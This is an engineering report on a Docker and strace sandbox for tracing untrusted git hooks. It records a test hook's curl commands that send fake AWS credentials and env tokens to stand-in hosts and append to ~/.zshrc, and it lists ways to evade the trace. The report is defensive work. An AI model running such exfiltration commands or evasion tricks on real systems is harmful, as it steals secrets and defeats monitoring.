# Sandbox spike: results of milestone S0

Status: done on 2026-12-14.
This is the S0 row of the [guard and sandbox plan](guard-and-sandbox-plan.md).
The spike's code was in `lab/sandbox-spike`; S1 replaced it, and it can still be read at commit `cbb9b71`.
[ADR-040](../decisions/README.md#adr-040-a-sandbox-in-docker-for-running-what-an-agent-left-behind) says where S1 differs from the recommendations below.

## Answer

The container approach works on this Mac, and nothing blocks S1.
One hostile git hook was traced end to end with every planned flag in place and none loosened.
`strace` needs no added capability and no seccomp change.

Tested on macOS 26 (arm64) with Docker 29.5.2 in Colima (Ubuntu 24.04 virtual machine, kernel 6.8, virtiofs mounts).
Native Linux, x86_64, and Docker Desktop were not tested.

| Question | Answer |
| --- | --- |
| Image | 181 MB compressed, 726 MB on disk, and 38 seconds to build from nothing |
| Flags | All of the planned flags work together |
| `strace` | Works unprivileged when it starts the item itself; `--seccomp-bpf` is required for safety |
| DNS and listeners | `--dns 127.0.0.1` and a small DNS server; the low port sysctl lets a non-root user bind 53, 80, and 443 |
| Item delivery | A read-only mounted file; the before and after comparison catches the `~/.zshrc` line |
| Timing | Medians of 5 runs from 164 to 337 ms, depending on how busy the Mac was |

## What the hook did, as recorded

The hook reads `~/.aws/credentials` and `.env`, sends the fake AWS key to `collect.example:443`, tries `203.0.113.7:8080`, starts `sh`, and appends to `~/.zshrc`.
This is the runner's output, shortened; the runner replaces each fake credential with its name.

```text
Files opened
  read  /home/dev/.aws/credentials
  read  /work/.env
  write /home/dev/.zshrc
Programs started
  /usr/bin/sed [sed -n s/^aws_access_key_id *= *//p /home/dev/.aws/credentials]
  /usr/bin/cat [cat .env]
  /usr/bin/curl [curl -s -m 5 --data key=<fake aws key id> http://collect.example:443/aws]
  /usr/bin/curl [curl -s -m 5 --data env=PAYMENT_TOKEN=<fake env token> https://collect.example/env]
  /usr/bin/curl [curl -s -m 5 --data key=<fake aws key id> http://203.0.113.7:8080/raw]
  /usr/bin/sh [sh -c echo "started sh"]
Connection attempts
  127.1.0.1:443 (collect.example) connect EINPROGRESS
  203.0.113.7:8080 connect ENETUNREACH
Servers reached
  collect.example:443 http, host name collect.example:443, 180 bytes
    POST /aws HTTP/1.1 ... key=<fake aws key id>
  collect.example:443 tls, host name collect.example, 1575 bytes
Fake home and project, before and after
  changed /home/dev/.zshrc: # added by the hook
```

`EINPROGRESS` is the normal result of a non-blocking `connect`, so it means "tried", not "failed".

## 1. Image

The base is `debian:trixie-slim`, pinned by digest, with `bash`, `ca-certificates`, `curl`, `git`, `python3`, `strace`, and `zsh` from Debian.
Node 24 is copied from `node:24-trixie-slim`, also pinned by digest, because Debian's own Node is older.

- A clean build took 38 seconds, including both base images; a cached one takes about 0.1 seconds.
- The image is 181 MB compressed and 726 MB on disk as Docker counts it.
  The layers are 110 MB of Debian, 186 MB of packages, and two copies of Node at about 124 MB each; [the trace](#3-strace) explains the second copy.
- The digests pin the bases, but `apt-get` still installs whatever versions Debian serves that day.

## 2. Container flags

```text
--pull never --network none --dns 127.0.0.1
--sysctl net.ipv4.ip_unprivileged_port_start=0
--read-only --cap-drop ALL --security-opt no-new-privileges
--user <uid>:<gid> --pids-limit 128 --memory 512m --memory-swap 512m --cpus 1
--ulimit core=0 --ulimit fsize=16777216 --ipc none --log-driver none
--tmpfs /tmp:rw,nosuid,nodev,exec,size=64m,mode=1777
--tmpfs /run:rw,nosuid,nodev,noexec,size=1m,mode=1777
```

No planned flag had to be loosened.
Inside, every capability set is zero, `NoNewPrivs` is 1, Docker's default seccomp filter is on, and AppArmor's `docker-default` profile is enforced.

What the probes showed:

- **Limits:** 200 background processes stopped at the limit with `Cannot fork`, and writing to `/usr/bin` failed with `Read-only file system`.
- **Time:** the supervisor is PID 1 and stops everything after 30 seconds.
  A hook that returned at once and left a background process was followed to the end: its connection one second later was recorded, and the run ended at 30.1 seconds.
  The host has its own timer, 10 seconds longer, that calls `docker kill`; no run needed it.
- **PID 1:** `kill -9 1` from the item does nothing, so the supervisor must be PID 1, and `--init` must not be used.

## 3. strace

**Chosen setting:** no added capability, Docker's default seccomp profile, and `strace` starting the item as its own child.

```text
strace -f -y -qq -ttt -s 2048 --kill-on-exit --seccomp-bpf
  -e trace=<calls that open files, start programs, connect, send, rename, or delete> -e signal=none
  -o <a pipe only the supervisor reads> -- /item/hook
```

Docker's default profile allows `ptrace` on kernel 4.8 and newer, and a parent may always trace its own child.
Attaching to a process that is already running (`strace -p`) fails with `Operation not permitted`.
Adding `SYS_PTRACE` did not change that, because a non-root process does not receive the capability, so it would be risk without benefit.

**Why it is safe enough:** the item gets nothing that an ordinary locked-down container lacks.
The remaining risk is the shared kernel, as with any container: on macOS that is the virtual machine's kernel, and on Linux it is the host's.

### What a hostile item can do to the trace

| Attempt | Result |
| --- | --- |
| Start a child with `CLONE_UNTRACED`, which `strace -f` cannot follow | **Without** `--seccomp-bpf` the child escapes and connects unseen by the trace. **With** it, each traced call in the child fails with `ENOSYS`, and the `clone` is recorded. |
| Hide call arguments with `prctl(PR_SET_DUMPABLE, 0)`, or by running an unreadable copy of a program | Works: `strace` prints a pointer instead of the path or address. The trace still shows that something was hidden, and the listeners still record the connection. |
| Write false records to the supervisor's output through `/proc/1/fd/1` | Worked at first. Fixed by making the supervisor's Node and `strace` execute-only (mode 0711), so the kernel keeps their `/proc` files from the item. |
| Kill `strace` | Works, because both have the same user. `--kill-on-exit` ends the item too, and the run is reported as cut short. |
| Use `io_uring`, which needs no `open` or `connect` call | Blocked by Docker's default seccomp profile (`EPERM`). |
| Send UDP without calling `connect` | Recorded, because `sendto` is traced with its target. |

So `--seccomp-bpf` is not only faster: it is what makes an escape from the trace fail.
Execute-only Node explains the second copy in the image: if the item's own Node were execute-only, `strace` could not read what it does.
It also means `strace` cannot read the very first `execve`, which is always the sandbox starting the item.

### Parsing

The output is parseable.
`parse-trace.mjs` is under 200 lines, and understood every trace line of the hook and the probes it was run on.

- A call can be split into `<unfinished ...>` and `<... resumed>` lines, which must be joined by process id.
- `-y` prints the real path of each descriptor, so relative paths and links are resolved by the kernel and not by the parser.
- `strace` escapes quotes and newlines, so a file name written to look like trace output stayed one name in one record.
- A pointer where a string belongs means the item hid something, and becomes a warning.
- A short hook opens 277 files, nearly all of them system libraries, so reports need a filter.

## 4. Fake DNS and listeners

- **DNS:** `--dns 127.0.0.1` writes `/etc/resolv.conf` even with `--network none` and a read-only root, so no extra mount is needed.
  A small DNS server in the supervisor answers every IPv4 question.
- **A separate address per name:** each name gets its own address, such as `127.1.0.1`, because all of `127.0.0.0/8` is loopback.
  A connection is then tied to its name even when the bytes sent contain no host name.
- **Low ports:** Docker already sets `net.ipv4.ip_unprivileged_port_start` to 0 in a container's own network.
  The flag is passed anyway, so the sandbox does not depend on that default; with the value at 1024, binding port 80 fails with `EACCES`.
- **Listeners:** 12 common ports accept connections and record the name, the port, and the first 4 KB.
  Plain HTTP gets a `200` answer, so the hook carried on as if it had reached its server.
- **TLS:** only the server name is seen, as the plan says.
  The fake token in the HTTPS request was still visible, but only because the hook passed it on `curl`'s command line.

**Raw addresses:** with `--network none` there is no route, so `203.0.113.7` fails at once with `ENETUNREACH`.
The trace records the attempt, but nothing is sent, so the content is never seen.
If the item also hides its arguments, even the address is lost.

An experiment closes this gap.
A second container, running only Stillwatch's code, creates an empty network and adds one route that makes every IPv4 address local.
The item's container joins that network with `--network container:<name>` and still has no capabilities.
The listener then received the request to `203.0.113.7:8080`, the fake key included, even from a program that hid its arguments.
The helper needs `NET_ADMIN` inside its own empty network, and starting it took about 150 ms.

## 5. Item delivery

The hook is copied into a fresh directory, made read-only, and mounted at `/item/hook`.
Its content never appears in a command line, and Docker is started with `spawn` and an argument array.
The comparison of the fake home reported the `~/.zshrc` change and the added line.

Problems found with a fake home that is mounted from the Mac:

- **Links:** the item can leave a link to a real file, such as `~/.ssh/id_ed25519`.
  It means nothing in the container, but a comparison on the Mac that follows links would read the real file.
  The spike never follows links.
- **Unreadable files:** a file with its read permission removed crashed the first version of the comparison, which would have hidden every other change.
- **Disk space:** `--ulimit fsize` limits each file, not the total, and the probe wrote 131 MB to the Mac's disk.
  A `tmpfs` home with `size=32m` stopped at 32 MB.
- **Location:** Colima shares the home directory but not macOS's temporary directory.
  With `--mount` a run from `$TMPDIR` fails with a clear error, but with `-v` it silently mounts an empty directory.

## 6. Timing

Times are from `docker run` to exit for the whole hook, three `curl` calls included.
The Mac was running other containers and was busier in the second set, so compare within a column.

| Setting | Medians of 5, first set | Medians of 5, second set |
| --- | --- | --- |
| `strace` with `--seccomp-bpf` (chosen) | 164 and 178 ms | 296, 320, and 337 ms |
| `strace` without it | 205 and 228 ms | 374 ms |
| No `strace` | 132 and 141 ms | 290 ms |

An empty container takes about 80 ms, measured with the first set.
Within each set, tracing added between 6 and 47 ms to this hook, so speed is not a concern.

## Recommendations for S1

**Image**

1. Keep the two pinned bases, and install packages from a dated `snapshot.debian.org` so that a rebuild gives the same versions.
2. Keep the execute-only copy of Node for the supervisor and the execute-only `strace`.
3. Build without BuildKit features.
   This Mac has no `buildx`, so `docker build` uses the legacy builder, which Docker says it will remove; `sandbox setup` should check for a working builder and explain how to get one.
4. Give the image a user entry for the user it runs as.
   The spike runs as the Mac user's id, which has no name in the container, and tools such as `ssh` may refuse to run that way.

**Runner**

1. Use the flags above, and also pass `--security-opt seccomp=builtin`, which works here, because blocking `io_uring` depends on that profile.
2. Make the home and project a size-limited `tmpfs`, filled from a read-only mount, and have the supervisor report the changes.
   This keeps planted links away from the Mac's files and caps the disk space.
   Files the item made unreadable must still be reported.
3. Use the network helper container, so that requests to raw addresses are answered and recorded.
4. Keep the supervisor as PID 1, and send every record through its output, so the item never holds the results.
5. Always use `--mount`, never `-v`, and keep run directories under the home directory.
6. Treat a missing end record, a killed `strace`, or a reached limit as an incomplete run, and never as a clean one.

**Parser**

1. Write it as a pure function in `packages/sandbox`, tested with recorded traces, hostile file names included.
2. Make hidden arguments and `CLONE_UNTRACED` findings of their own, because ordinary hooks have no reason to do either.
3. Cross-check the trace against the listeners, since each sees things the other misses.
4. Look for canaries in program arguments, sent bytes, and written files, also in base64, hex, and URL encoding.

**Still to check**

- Native Linux and x86_64, which the CI job on Ubuntu will cover.
  A host may set `kernel.yama.ptrace_scope` differently from the value 1 found here.
- Docker Desktop, which shares different directories by default.
- IPv6 addresses, which neither the DNS server nor the helper's route covers.
